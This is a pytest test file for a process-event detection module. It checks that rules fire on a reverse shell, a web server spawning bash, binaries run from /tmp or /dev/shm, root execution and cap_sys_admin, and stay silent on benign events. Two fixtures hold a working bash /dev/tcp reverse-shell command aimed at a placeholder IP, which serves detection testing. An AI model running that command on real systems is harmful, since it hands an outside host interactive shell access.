from detection.process_rules import detect_all


def make_event(process):
    return {
        "event_id": "proc_test_001",
        "event_timestamp": "2026-11-28T00:00:00Z",
        "event_type": "process_exec",
        "process": process
    }


def test_reverse_shell():
    event = make_event({
        "command": "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1"
    })

    alerts = detect_all(event)

    assert any(a["rule_id"] == "PROC001" for a in alerts)


def test_parent_child():
    event = make_event({
        "parent_name": "apache2",
        "name": "bash"
    })

    alerts = detect_all(event)

    assert any(a["rule_id"] == "PROC002" for a in alerts)


def test_unusual_execution():
    event = make_event({
        "executable_path": "/tmp/suspicious"
    })

    alerts = detect_all(event)

    assert any(a["rule_id"] == "PROC003" for a in alerts)


def test_privileged_execution():
    event = make_event({
        "uid": 0,
        "executable_path": "/tmp/suspicious"
    })

    alerts = detect_all(event)

    assert any(a["rule_id"] == "PROC004" for a in alerts)


def test_suspicious_capabilities():
    event = make_event({
        "capabilities": ["cap_sys_admin"]
    })

    alerts = detect_all(event)

    assert any(a["rule_id"] == "PROC005" for a in alerts)


def test_legitimate_process():
    event = make_event({
        "name": "ls",
        "parent_name": "bash",
        "uid": 1000,
        "executable_path": "/usr/bin/ls",
        "capabilities": []
    })

    alerts = detect_all(event)

    assert alerts == []


def test_missing_process_information():
    event = {
        "event_id": "proc_test_002",
        "event_type": "process_exec"
    }

    alerts = detect_all(event)

    assert alerts == []
def test_collector_format_reverse_shell():
    event = {
        "event_timestamp": "2026-12-02T12:00:00+00:00",
        "event_context": {"event_id": "audit-123"},
        "identity": {
            "pid": 4321,
            "name": "bash",
            "uids": {"real": 1000, "effective": 1000}
        },
        "execution": {
            "executable_path": "/usr/bin/bash",
            "arguments": [
                "bash", "-i", ">&",
                "/dev/tcp/192.0.2.1/4444", "0>&1"
            ]
        },
        "relationships": {
            "parent_pid": 4000,
            "parent": {"identity": {"name": "sshd"}}
        }
    }

    alerts = detect_all(event)

    assert any(a["rule_id"] == "PROC001" for a in alerts)
    assert any(a["event_id"] == "audit-123" for a in alerts)


def test_collector_format_parent_child():
    event = {
        "event_context": {"event_id": "audit-124"},
        "identity": {
            "pid": 4322,
            "name": "bash",
            "uids": {"real": 1000, "effective": 1000}
        },
        "execution": {
            "executable_path": "/usr/bin/bash",
            "arguments": ["bash"]
        },
        "relationships": {
            "parent_pid": 4000,
            "parent": {"identity": {"name": "apache2"}}
        }
    }

    alerts = detect_all(event)

    assert any(a["rule_id"] == "PROC002" for a in alerts)


def test_collector_format_unusual_execution():
    event = {
        "identity": {
            "pid": 4323,
            "name": "malware",
            "uids": {"real": 1000, "effective": 1000}
        },
        "execution": {
            "executable_path": "/tmp/suspicious",
            "arguments": ["suspicious"]
        },
        "relationships": {"parent_pid": 4000}
    }

    alerts = detect_all(event)

    assert any(a["rule_id"] == "PROC003" for a in alerts)


def test_collector_format_privileged_execution():
    event = {
        "identity": {
            "pid": 4324,
            "name": "suspicious",
            "uids": {"real": 0, "effective": 0}
        },
        "execution": {
            "executable_path": "/dev/shm/suspicious",
            "arguments": ["suspicious"]
        },
        "relationships": {"parent_pid": 4000}
    }

    alerts = detect_all(event)

    assert any(a["rule_id"] == "PROC004" for a in alerts)
